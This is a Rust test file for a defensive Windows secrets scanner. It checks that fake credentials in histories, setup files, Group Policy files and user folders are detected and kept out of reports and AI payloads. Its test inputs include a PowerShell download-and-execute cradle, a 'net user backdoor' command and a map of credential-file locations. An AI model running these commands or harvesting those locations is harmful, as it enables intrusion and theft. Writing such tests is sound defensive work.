use crate::lenient::{Get, list, str_of, text};
use crate::model::Item;
use serde_json::{Value, json};
use std::fs;
use std::path::{Path, PathBuf};

use super::files::*;
use super::kinds::*;
use super::*;

// Obviously fake values in the formats real ones use.
const FAKE_AWS: &str = "AKIAEXAMPLEEXAMPLE00";
const FAKE_GITHUB: &str = "ghp_EXAMPLEexampleEXAMPLEexample00000000";
const FAKE_OPENAI: &str = "sk-proj-EXAMPLEexampleEXAMPLE0000";
const FAKE_ANTHROPIC: &str = "sk-ant-api03-EXAMPLEexampleEXAMPLE00";
const FAKE_PASSWORD: &str = "Contoso-Fake-Pa55word!";
const FAKE_SECRET: &str = "fake-secret-value-0000-example";

fn fakes() -> [&'static str; 6] {
    [
        FAKE_AWS,
        FAKE_GITHUB,
        FAKE_OPENAI,
        FAKE_ANTHROPIC,
        FAKE_PASSWORD,
        FAKE_SECRET,
    ]
}

#[test]
fn line_patterns_find_secrets_and_skip_placeholders() {
    let cases: &[(&str, &[&str])] = &[
        (&format!("$env:AWS_ACCESS_KEY_ID = '{FAKE_AWS}'"), &["aws_key"]),
        (
            &format!("git clone https://{FAKE_GITHUB}@github.com/contoso/app"),
            &["github_token"],
        ),
        (
            &format!("curl -H \"Authorization: Bearer {FAKE_OPENAI}\""),
            &["openai_key", "bearer_token"],
        ),
        (&format!("$k = \"{FAKE_ANTHROPIC}\""), &["anthropic_key"]),
        (
            &format!("$s = ConvertTo-SecureString \"{FAKE_PASSWORD}\" -AsPlainText -Force"),
            &["password"],
        ),
        (&format!("net user jdoe {FAKE_PASSWORD} /add"), &["password"]),
        (
            &format!("cmdkey /generic:host /user:jdoe /pass:{FAKE_PASSWORD}"),
            &["password"],
        ),
        (
            &format!("Connect-Thing -Server db -Password {FAKE_PASSWORD}"),
            &["password"],
        ),
        (
            &format!("Server=db;Database=app;User Id=sa;Password={FAKE_PASSWORD};"),
            &["connection_string"],
        ),
        (&format!("client_secret = {FAKE_SECRET}"), &["secret"]),
    ];
    for (line, expected) in cases {
        let mut got = line_kinds(line);
        got.sort_unstable();
        let mut want = expected.to_vec();
        want.sort_unstable();
        assert_eq!(got, want, "{line}");
    }
    for quiet in [
        "$s = ConvertTo-SecureString $plain -AsPlainText -Force",
        "$cred = Get-Credential",
        "Connect-Thing -Password $secure",
        "net user jdoe * /add",
        "net user jdoe /delete",
        "msbuild app.sln /p:Configuration=Release",
        "$password = Read-Host -AsSecureString",
        "password = ${DB_PASSWORD}",
        "token: <your token here>",
        "password=********",
        "Get-ChildItem -Path C:\\Users\\jdoe",
    ] {
        assert!(line_kinds(quiet).is_empty(), "{quiet}: {:?}", line_kinds(quiet));
    }
}

#[test]
fn the_excerpt_scrubber_hides_every_value_this_module_finds() {
    const FAKE_PAT: &str = "github_pat_EXAMPLEexampleEXAMPLEexample00000000000000";
    const FAKE_ASIA: &str = "ASIAEXAMPLEEXAMPLE00";
    const FAKE_AZURE: &str = "EXAMPLEexampleEXAMPLEexample0000==";
    const FAKE_GEMINI: &str = "fake-gemini-key-0000-example";
    let lines = [
        format!("$env:AWS_ACCESS_KEY_ID = '{FAKE_AWS}'"),
        format!("git clone https://{FAKE_GITHUB}@github.com/contoso/app"),
        format!("curl -H \"Authorization: Bearer {FAKE_OPENAI}\""),
        format!("$k = \"{FAKE_ANTHROPIC}\""),
        format!("$s = ConvertTo-SecureString \"{FAKE_PASSWORD}\" -AsPlainText -Force"),
        format!("net user jdoe {FAKE_PASSWORD} /add"),
        format!("net user backdoor {FAKE_PASSWORD} /add"),
        format!("cmdkey /generic:host /user:jdoe /pass:{FAKE_PASSWORD}"),
        format!("Connect-Thing -Server db -Password {FAKE_PASSWORD}"),
        format!("Server=db;Database=app;User Id=sa;Password={FAKE_PASSWORD};"),
        format!("client_secret = {FAKE_SECRET}"),
        format!("$dbPassword=\"{FAKE_PASSWORD}\""),
        format!("$env:GEMINI_API_KEY={FAKE_GEMINI}"),
        format!("GEMINI_API_KEY={FAKE_GEMINI}"),
        format!("git remote add origin https://x:{FAKE_PAT}@github.com/contoso/app"),
        format!("$env:AWS_SESSION = '{FAKE_ASIA}'"),
        format!("DefaultEndpointsProtocol=https;AccountName=contoso;AccountKey={FAKE_AZURE};"),
        format!("Invoke-WebRequest https://jdoe:{FAKE_PASSWORD}@files.contoso.example/x"),
    ];
    let values = [
        FAKE_AWS,
        FAKE_GITHUB,
        FAKE_OPENAI,
        FAKE_ANTHROPIC,
        FAKE_PASSWORD,
        FAKE_SECRET,
        FAKE_PAT,
        FAKE_ASIA,
        FAKE_AZURE,
        FAKE_GEMINI,
    ];
    for line in &lines {
        let scrubbed = crate::privacy::scrub_secrets(line);
        for value in values {
            assert!(
                !scrubbed.contains(value),
                "{value} left in {scrubbed:?} (from {line:?})"
            );
        }
    }
    // Several lines at once (a profile snippet) and placeholders kept as they are.
    let block = lines.join("\n");
    let scrubbed = crate::privacy::scrub_secrets(&block);
    assert_eq!(scrubbed.lines().count(), lines.len());
    for value in values {
        assert!(!scrubbed.contains(value), "{value} left in the block");
    }
    for quiet in [
        "$s = ConvertTo-SecureString $plain -AsPlainText -Force",
        "net user jdoe * /add",
        "msbuild app.sln /p:Configuration=Release",
        "Get-ChildItem -Path C:\\Users\\jdoe",
    ] {
        assert_eq!(crate::privacy::scrub_secrets(quiet), quiet);
    }
}

#[test]
fn setup_files_ignore_the_value_windows_deleted() {
    let filled =
        "<AutoLogon>\n<Password>\n<Value>Q29udG9zbw==</Value>\n<PlainText>false</PlainText>\n</Password>\n</AutoLogon>";
    let found = unattend_found(filled);
    assert_eq!(found.kinds, ["unattend_password"]);
    assert_eq!(found.lines, [2]);
    let cleaned = "<Password><Value>*SENSITIVE*DATA*DELETED*</Value></Password>";
    assert!(unattend_found(cleaned).is_empty());
    assert!(unattend_found("<Password><Value></Value></Password>").is_empty());
    assert_eq!(
        unattend_found("[GuiUnattended]\nAdminPassword=\"Fake\"\n").kinds,
        ["unattend_password"]
    );
    let gpp = r#"<Properties action="U" userName="jdoe" cpassword="j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw" />"#;
    assert_eq!(gpp_found(gpp).kinds, ["gpp_cpassword"]);
    assert!(gpp_found(r#"<Properties cpassword="" />"#).is_empty());
}

#[test]
fn private_keys_count_only_without_a_passphrase() {
    let pem = "-----BEGIN RSA PRIVATE KEY-----\nMIIEfakefake\n-----END RSA PRIVATE KEY-----\n";
    assert!(private_key_found(pem));
    let encrypted =
        "-----BEGIN RSA PRIVATE KEY-----\nProc-Type: 4,ENCRYPTED\nDEK-Info: x\n\nabc\n-----END RSA PRIVATE KEY-----";
    assert!(!private_key_found(encrypted));
    assert!(!private_key_found(
        "-----BEGIN ENCRYPTED PRIVATE KEY-----\nabc\n-----END ENCRYPTED PRIVATE KEY-----"
    ));
    assert!(!private_key_found(
        "-----BEGIN PUBLIC KEY-----\nabc\n-----END PUBLIC KEY-----"
    ));
    // OpenSSH: the cipher name after the magic says whether a passphrase protects it.
    let openssh = |cipher: &str| {
        let mut bytes = b"openssh-key-v1\0".to_vec();
        bytes.extend((cipher.len() as u32).to_be_bytes());
        bytes.extend(cipher.as_bytes());
        bytes.extend([0u8; 12]);
        format!(
            "-----BEGIN OPENSSH PRIVATE KEY-----\n{}\n-----END OPENSSH PRIVATE KEY-----",
            b64(&bytes)
        )
    };
    assert!(private_key_found(&openssh("none")));
    assert!(!private_key_found(&openssh("aes256-ctr")));
    assert!(private_key_found(
        "PuTTY-User-Key-File-3: ssh-ed25519\nEncryption: none\n"
    ));
    assert!(!private_key_found(
        "PuTTY-User-Key-File-3: ssh-ed25519\nEncryption: aes256-cbc\n"
    ));
}

fn b64(bytes: &[u8]) -> String {
    const A: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in bytes.chunks(3) {
        let n = chunk
            .iter()
            .enumerate()
            .fold(0u32, |acc, (i, b)| acc | (u32::from(*b) << (16 - 8 * i)));
        for i in 0..=chunk.len() {
            out.push(A[((n >> (18 - 6 * i)) & 63) as usize] as char);
        }
    }
    out
}

#[test]
fn file_names_decide_what_is_opened() {
    let kind = |p: &str| file_kind(Path::new(p));
    assert_eq!(kind(r"C:\Users\jdoe\Desktop\server.rdp"), Some(FileKind::Rdp));
    assert_eq!(kind(r"C:\Users\jdoe\Documents\app\.env"), Some(FileKind::Env));
    assert_eq!(kind(r"C:\Users\jdoe\Documents\app\.env.local"), Some(FileKind::Env));
    assert_eq!(kind(r"C:\Users\jdoe\.ssh\id_ed25519"), Some(FileKind::Key));
    assert_eq!(kind(r"C:\Users\jdoe\.ssh\id_ed25519.pub"), None);
    assert_eq!(kind(r"C:\Users\jdoe\.aws\credentials"), Some(FileKind::AwsCredentials));
    assert_eq!(kind(r"C:\Users\jdoe\.config\gh\hosts.yml"), Some(FileKind::ConfigText));
    assert_eq!(
        kind(r"C:\Users\jdoe\Desktop\Passwords.txt"),
        Some(FileKind::PasswordList)
    );
    assert_eq!(
        kind(r"C:\Users\jdoe\Documents\contraseñas.txt"),
        Some(FileKind::PasswordList)
    );
    assert_eq!(kind(r"C:\Users\jdoe\Documents\vault.kdbx"), Some(FileKind::Kdbx));
    assert_eq!(kind(r"C:\Users\jdoe\Documents\report.docx"), None);
    assert_eq!(kind(r"C:\Users\jdoe\Documents\notes.txt"), None);
}

/// A temporary folder tree, deleted when the test ends.
struct Tree(PathBuf);

impl Tree {
    fn new(name: &str) -> Self {
        let root = std::env::temp_dir().join(format!("vigil-secrets-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&root);
        fs::create_dir_all(&root).expect("temp tree");
        Self(root)
    }

    fn file(&self, relative: &str, content: &str) -> PathBuf {
        let path = self.0.join(relative);
        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent).expect("folder");
        }
        fs::write(&path, content).expect("file");
        path
    }
}

impl Drop for Tree {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

/// A fictitious computer full of fake secrets, collected with the real collector.
fn fake_computer(tree: &Tree) -> Value {
    let history = tree.file(
        r"Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt",
        &format!(
            "Get-Process\n$s = ConvertTo-SecureString \"{FAKE_PASSWORD}\" -AsPlainText -Force\nGet-Service\n$env:OPENAI_API_KEY='{FAKE_OPENAI}'\n"
        ),
    );
    let unattend = tree.file(
        r"Windows\Panther\unattend.xml",
        &format!("<UserAccounts><AdministratorPassword><Value>{FAKE_PASSWORD}</Value></AdministratorPassword>\n<LocalAccounts><LocalAccount><Password>\n<Value>{FAKE_PASSWORD}</Value></Password></LocalAccount></LocalAccounts></UserAccounts>"),
    );
    tree.file(
        r"ProgramData\GP\{31B2F340}\Machine\Preferences\Groups\Groups.xml",
        r#"<User name="Administrator"><Properties cpassword="j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw" userName="Administrator" /></User>"#,
    );
    tree.file(
        r"jdoe\.aws\credentials",
        &format!("[default]\naws_access_key_id = {FAKE_AWS}\naws_secret_access_key = {FAKE_SECRET}\n"),
    );
    tree.file(
        r"jdoe\.git-credentials",
        &format!("https://jdoe:{FAKE_GITHUB}@github.com\n"),
    );
    tree.file(
        r"jdoe\Documents\app\.env",
        &format!("DB_HOST=localhost\nDB_PASSWORD={FAKE_PASSWORD}\nANTHROPIC_API_KEY={FAKE_ANTHROPIC}\nEMPTY_TOKEN=\n"),
    );
    tree.file(r"jdoe\Desktop\passwords.txt", &format!("bank: {FAKE_PASSWORD}\n"));
    tree.file(r"jdoe\Documents\vault.kdbx", "not a real database");
    tree.file(
        r"jdoe\.ssh\id_rsa",
        "-----BEGIN RSA PRIVATE KEY-----\nMIIEfakefakefake\n-----END RSA PRIVATE KEY-----\n",
    );
    tree.file(r"jdoe\Documents\deep\a\b\c\.env", &format!("TOKEN={FAKE_SECRET}\n"));
    let places = Places {
        histories: vec![(history, String::new())],
        setup_files: vec![unattend, tree.0.join(r"Windows\Panther\missing.xml")],
        gpp_roots: vec![tree.0.join(r"ProgramData\GP")],
        user_roots: vec![
            (tree.0.join("jdoe"), 0),
            (tree.0.join(r"jdoe\.aws"), 2),
            (tree.0.join(r"jdoe\.ssh"), 2),
            (tree.0.join(r"jdoe\Desktop"), 2),
            (tree.0.join(r"jdoe\Documents"), 2),
        ],
        registry: false,
    };
    collect_from(&places, false)
}

fn by_source<'a>(collected: &'a Value, source: &str) -> Vec<&'a Value> {
    list(collected.at("entries"))
        .iter()
        .filter(|e| str_of(e.at("source")) == source)
        .collect()
}

#[test]
fn the_collector_finds_each_place_and_keeps_no_value() {
    let tree = Tree::new("collect");
    let collected = fake_computer(&tree);
    let dump = collected.to_string();
    for fake in fakes() {
        assert!(!dump.contains(fake), "a value leaked into the inventory: {fake}");
    }
    let history = by_source(&collected, "ps_history");
    assert_eq!(history.len(), 1);
    assert_eq!(history[0].at("lines"), &json!([2, 4]));
    assert_eq!(by_source(&collected, "setup_file").len(), 1);
    assert_eq!(by_source(&collected, "setup_file")[0].at("count"), &json!(2));
    assert_eq!(by_source(&collected, "group_policy").len(), 1);
    let files: Vec<String> = by_source(&collected, "user_file")
        .iter()
        .map(|e| file_name(&text(e.at("path"))))
        .collect();
    for expected in [
        "credentials",
        ".git-credentials",
        ".env",
        "passwords.txt",
        "vault.kdbx",
        "id_rsa",
    ] {
        assert!(files.contains(&expected.to_string()), "{expected} in {files:?}");
    }
    // Depth 2 under Documents: deep\a\b\c\.env is out of reach.
    assert_eq!(files.iter().filter(|f| *f == ".env").count(), 1, "{files:?}");
    assert_eq!(
        collected.at("stats").at("files_read"),
        &json!(8),
        "the database is never opened"
    );
    assert!(
        !list(collected.at("notes")).is_empty(),
        "not elevated: other accounts were not checked"
    );
}

#[test]
fn the_report_the_html_and_the_ai_payload_never_hold_a_value() {
    let tree = Tree::new("leak");
    let collected = fake_computer(&tree);
    let raw = json!({
        "meta": {"is_admin": true, "user": "jdoe", "computer": "PC-VICTIM"},
        "system": {"defender": {"realtime": true, "antivirus": true}},
        "sysconfig": {SECTION: collected},
    });
    let mut analysis = crate::run_analysis(&raw, false);
    let secret_items: Vec<&Item> = analysis
        .items
        .iter()
        .filter(|i| i.facts.at("category") == "secrets")
        .collect();
    assert!(secret_items.len() >= 8, "{}", secret_items.len());
    let shared: Vec<&&Item> = secret_items
        .iter()
        .filter(|i| i.facts.at("exposure") == "shared")
        .collect();
    assert_eq!(shared.len(), 2, "unattend.xml and the Group Policy file");
    assert!(shared.iter().all(|i| i.score >= 60), "readable by every user: high");

    let json_report = crate::report::render_json(&analysis);
    let html = crate::report::render_html(&analysis);
    let sent = std::sync::Arc::new(std::sync::Mutex::new(String::new()));
    let capture = std::sync::Arc::clone(&sent);
    let provider = crate::ai::Provider::custom(
        "test",
        "fake-model",
        "a test function",
        Box::new(move |system, user, _schema| {
            if let Ok(mut all) = capture.lock() {
                all.push_str(system);
                all.push_str(user);
            }
            Err(crate::ai::failed("no model in tests"))
        }),
    );
    let sent_file = tree.0.join("sent-to-ai.json");
    let _ = crate::ai::ai_analyze(&mut analysis, &provider, true, &|_| {}, Some(&sent_file));
    let to_ai = sent.lock().map(|s| s.clone()).unwrap_or_default();
    let saved = fs::read_to_string(&sent_file).unwrap_or_default();
    assert!(
        to_ai.contains("unattend.xml"),
        "the secret findings do reach the AI, without values"
    );
    let exports = exports_of(&analysis);
    assert!(
        exports[0].contains("unattend.xml"),
        "the CSV export lists the findings: {}",
        exports[0]
    );
    for fake in fakes() {
        assert!(!json_report.contains(fake), "report JSON holds {fake}");
        assert!(!html.contains(fake), "report HTML holds {fake}");
        assert!(!to_ai.contains(fake), "AI payload holds {fake}");
        assert!(!saved.contains(fake), "sent-to-ai file holds {fake}");
        for export in &exports {
            assert!(!export.contains(fake), "an export holds {fake}");
        }
    }
}

/// The CSV and SARIF exports of every finding, trusted ones included.
fn exports_of(analysis: &crate::model::Analysis) -> Vec<String> {
    let options = crate::export::Options {
        anonymize: false,
        include_trusted: true,
    };
    [crate::export::Format::Csv, crate::export::Format::Sarif]
        .into_iter()
        .map(|format| String::from_utf8(crate::export::render(analysis, format, options)).unwrap_or_default())
        .collect()
}

/// A risky PowerShell history line and a flagged profile become findings with an excerpt; the
/// excerpt must not carry the password or key in them (report, HTML, AI payload).
#[test]
fn history_and_profile_excerpts_never_hold_a_value() {
    const FAKE_GEMINI: &str = "fake-gemini-key-0000-example";
    let cradle = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a.ps1')";
    let history = format!("net user backdoor {FAKE_PASSWORD} /add; {cradle}");
    let secure = format!(
        "$p = ConvertTo-SecureString \"{FAKE_PASSWORD}\" -AsPlainText -Force; $env:GEMINI_API_KEY={FAKE_GEMINI}; {cradle}"
    );
    let profile = format!("$dbPassword=\"{FAKE_PASSWORD}\"\n$key = '{FAKE_AWS}'\n{cradle}\n");
    let raw = json!({
        "meta": {"is_admin": true, "user": "jdoe", "computer": "PC-VICTIM"},
        "system": {"defender": {"realtime": true, "antivirus": true}},
        "events": {"ps_commands": [
            {"cmd": history, "last": "2026-11-20T10:00:00", "n": 1},
            {"cmd": secure, "last": "2026-11-20T10:05:00", "n": 2},
        ]},
        "sysconfig": {"persistence": {"ps_profiles": [
            {"path": r"C:\Users\jdoe\Documents\WindowsPowerShell\profile.ps1", "scope": "user", "content": profile},
        ]}},
    });
    let mut analysis = crate::run_analysis(&raw, false);
    let json_report = crate::report::render_json(&analysis);
    assert!(
        json_report.contains("DownloadString"),
        "the history line and the profile are findings with an excerpt"
    );
    let html = crate::report::render_html(&analysis);
    let sent = std::sync::Arc::new(std::sync::Mutex::new(String::new()));
    let capture = std::sync::Arc::clone(&sent);
    let provider = crate::ai::Provider::custom(
        "test",
        "fake-model",
        "a test function",
        Box::new(move |system, user, _schema| {
            if let Ok(mut all) = capture.lock() {
                all.push_str(system);
                all.push_str(user);
            }
            Err(crate::ai::failed("no model in tests"))
        }),
    );
    let _ = crate::ai::ai_analyze(&mut analysis, &provider, true, &|_| {}, None);
    let to_ai = sent.lock().map(|s| s.clone()).unwrap_or_default();
    let exports = exports_of(&analysis);
    assert!(
        exports[0].contains("DownloadString"),
        "the CSV export keeps the excerpts: {}",
        exports[0]
    );
    for fake in [FAKE_PASSWORD, FAKE_GEMINI, FAKE_AWS] {
        assert!(!json_report.contains(fake), "report JSON holds {fake}");
        assert!(!html.contains(fake), "report HTML holds {fake}");
        assert!(!to_ai.contains(fake), "AI payload holds {fake}");
        for export in &exports {
            assert!(!export.contains(fake), "an export holds {fake}");
        }
    }
}

#[cfg(windows)]
#[test]
fn links_are_never_followed() {
    let tree = Tree::new("links");
    let outside = Tree::new("links-target");
    outside.file(r"secret\.env", &format!("API_TOKEN={FAKE_SECRET}\n"));
    fs::create_dir_all(tree.0.join("Documents")).expect("folder");
    vigil_testkit::junction(&tree.0.join(r"Documents\linked"), &outside.0.join("secret"));
    let places = Places {
        user_roots: vec![(tree.0.join("Documents"), 2)],
        ..Places::default()
    };
    let collected = collect_from(&places, true);
    assert!(list(collected.at("entries")).is_empty(), "{collected}");
    assert_eq!(collected.at("stats").at("skipped_links"), &json!(1));
}

#[test]
fn many_files_of_one_kind_become_one_finding() {
    let key = |n: usize| {
        json!({"source": "user_file", "path": format!(r"C:\Users\jdoe\Documents\app{n}\server.key"),
               "exposure": "user", "kinds": ["private_key"], "lines": [], "count": 1})
    };
    let mut entries: Vec<Value> = (0..7).map(key).collect();
    entries.push(json!({"source": "user_file", "path": r"C:\Users\jdoe\.aws\credentials",
                        "exposure": "user", "kinds": ["aws_credentials"], "lines": [3], "count": 1}));
    let raw = json!({"sysconfig": {SECTION: {"entries": entries}}});
    let found = items(&raw);
    assert_eq!(found.len(), 2, "seven keys in one finding, the AWS file on its own");
    let group = found
        .iter()
        .find(|i| i.facts.at("topic") == "secret_private_key")
        .expect("grouped keys");
    assert_eq!(group.facts.at("files"), &json!(7));
    assert_eq!(list(group.facts.at("paths")).len(), 7);
    assert!(group.score >= 30, "{}", group.score);
}

#[test]
fn the_budget_stops_the_walk() {
    let mut budget = Budget {
        files: MAX_FILES,
        ..Budget::default()
    };
    assert!(!budget.can_read());
    assert!(budget.exhausted);
    let mut budget = Budget {
        entries: MAX_ENTRIES,
        ..Budget::default()
    };
    assert!(!budget.entry());
    assert!(budget.exhausted);
}

/// Counts by kind on this computer (never paths or values):
/// `cargo test -p vigil-scan secrets::tests::live_counts -- --ignored --nocapture`
#[test]
#[ignore = "reads this computer"]
fn live_counts() {
    let started = std::time::Instant::now();
    let collected = collect(crate::collect::is_admin());
    let mut by_kind: std::collections::BTreeMap<String, usize> = std::collections::BTreeMap::new();
    let mut by_source: std::collections::BTreeMap<String, usize> = std::collections::BTreeMap::new();
    for e in list(collected.at("entries")) {
        *by_source.entry(str_of(e.at("source"))).or_default() += 1;
        for k in list(e.at("kinds")) {
            *by_kind.entry(str_of(k)).or_default() += 1;
        }
    }
    println!(
        "places {by_source:?} kinds {by_kind:?} stats {} in {:?}",
        collected.at("stats"),
        started.elapsed()
    );
}
